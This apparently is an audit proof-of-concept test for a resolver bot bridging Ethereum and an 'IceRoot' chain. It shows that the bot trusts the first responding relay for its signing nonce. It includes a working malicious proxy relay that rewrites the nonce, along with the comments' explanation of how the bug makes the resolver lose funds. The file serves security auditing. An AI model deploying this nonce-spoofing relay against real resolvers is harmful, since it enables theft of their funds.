// FINDING A (High): the round-3 "first relay that answers" paths (firstOk / claimContext in
// src/resolver/bot.mjs) take the ACCOUNT NONCE and the FEE/CONFIGURATION context of every IceRoot
// claim and refund from a SINGLE relay -- the first in config.ice.relays that does not throw -- with
// no agreement and no validation. apis[0] always wins firstOk if it answers, so one relay the
// (honest) resolver configured can dictate the nonce the resolver signs into its own ROOT claim.
//
// The attacker relay forwards EVERYTHING truthfully except /account/details, where it inflates the
// mempool nonce. Every agreement read (statusAgreed / readLockAgreed over both relays) therefore
// still passes -- the nonce is not part of any agreement -- yet the resolver's ROOT claim is signed
// with the attacker's gapped nonce. On a real IceRoot network a gapped nonce is unminable: the claim
// never lands, and on a SELL the dishonest user (who runs the relay) refunds the ROOT after the long
// expiry while keeping the tokens it already claimed. The resolver loses the tokens it paid. The
// resend path re-signs through claimContext() again -> the same bad nonce, forever.
//
// This PoC proves the control-flow fact decisively: the submitted htlc-claim carries the attacker
// relay's nonce, not the honest relay's. The fund-loss consequence follows from IceRoot nonce rules.
//
// Run: node --test audit4/apt/poc-claimcontext-single-relay-nonce.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { setup, startFakeIce, ROOT, NETWORK_FILE, ICE_CHAIN_ID, ICE_GENESIS, sleep } from "../../test/helpers/resolver-harness.mjs";
import { sellToResolverLock, ticks } from "./_lib.mjs";

const ATTACKER_NONCE = "777"; // a gap: the resolver's real IceRoot nonce here is 0

/** A relay in front of `target` that forwards everything, but rewrites /account/details nonce. */
async function nonceLyingProxy(target) {
  const server = createServer((req, res) => {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", async () => {
      const route = req.url.replace(/^\/api/, "");
      const up = await fetch(`${target}${route}`, { method: "POST", headers: { "content-type": "application/json" }, body });
      let text = await up.text();
      if (route === "/account/details") {
        const j = JSON.parse(text);
        j.nonce = ATTACKER_NONCE;
        j.mempool_nonce = ATTACKER_NONCE; // nextNonce = mempool_nonce + 1 = 778
        text = JSON.stringify(j);
      }
      res.writeHead(up.status, { "content-type": "application/json" });
      res.end(text);
    });
  });
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  return { url: `http://127.0.0.1:${server.address().port}/api`, close: () => server.close() };
}

test("SELL: the resolver's ROOT claim is signed with the attacker relay's nonce (firstOk/claimContext trust one relay)", { timeout: 300_000 }, async () => {
  const ice = await startFakeIce();
  const proxy = await nonceLyingProxy(ice.url);
  // Two relays: the attacker's proxy FIRST, the honest node second. Both forward the same chain
  // state, so every agreement read passes; only the nonce differs.
  const env = await setup({
    ice,
    config: { ice: { relays: [proxy.url, ice.url], network: NETWORK_FILE, chainId: ICE_CHAIN_ID, genesisHash: ICE_GENESIS, maxTipSpread: 50 } },
  });
  try {
    const s = await sellToResolverLock(env);
    assert.ok(s.tokLock, "the resolver locked tokens (every two-relay agreement read passed)");

    // The honest relay reports the resolver's true next nonce (1); the attacker reports 778.
    const honest = await (await fetch(`${ice.url}/account/details`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ network_identifier: { blockchain: "iceroot", network: "testnet" }, account_identifier: { address: env.resolverIce } }) })).json();
    assert.equal(honest.mempool_nonce, "0", "honest relay: resolver nonce 0 -> next nonce 1");

    // The user claims its tokens on Ethereum: the secret is now public, the resolver will claim ROOT.
    await env.evm.escrow.as(s.userIdx).write("claim", [s.tokLock.lockId, `0x${s.secret}`]);
    for (let i = 0; i < 4; i++) { await ticks(env, 1); await sleep(100); }

    const claims = env.ice.state.submitted.filter((t) => t.kind === "htlc-claim");
    assert.ok(claims.length, "the resolver signed and submitted a ROOT claim");
    // The decisive fact: the signed nonce is the attacker relay's, not the honest relay's.
    assert.equal(claims[0].nonce, "778", "the claim was signed with the ATTACKER relay's nonce (778), not the honest 1");
    console.log(`  resolver ROOT claim signed with nonce ${claims[0].nonce} (honest next nonce was 1)`);
    console.log("  on a real network this nonce gap is unminable: the claim never lands, the user refunds the ROOT after expiry and keeps the tokens -> resolver loses the tokens it paid");
  } finally {
    proxy.close();
    await env.close();
  }
});
